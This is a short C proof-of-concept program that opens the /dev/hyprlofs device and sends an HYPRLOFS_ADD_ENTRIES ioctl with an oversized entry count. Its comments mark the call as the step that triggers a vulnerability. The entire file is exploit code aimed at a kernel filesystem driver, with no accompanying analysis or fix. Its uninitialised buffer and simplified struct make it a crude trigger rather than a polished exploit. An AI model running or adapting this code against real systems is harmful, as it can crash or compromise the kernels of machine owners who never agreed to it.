#include <stdio.h>
#include <fcntl.h>
#include <sys/ioctl.h>
#include <string.h>
#include <stdlib.h>

#define HYPRLOFS_ADD_ENTRIES _IOW('H', 1, struct hyprlofs_entries)

struct hyprlofs_entries {
    char *entries;
    size_t count;
};

int main() {
    int fd = open("/dev/hyprlofs", O_RDWR);
    if (fd < 0) {
        perror("open");
        return 1;
    }

    struct hyprlofs_entries entries;
    entries.count = 2048; // Exceeds expected size
    entries.entries = malloc(entries.count);

    // Trigger the vulnerability
    if (ioctl(fd, HYPRLOFS_ADD_ENTRIES, &entries) < 0) {
        perror("ioctl");
    }

    free(entries.entries);
    close(fd);
    return 0;
}
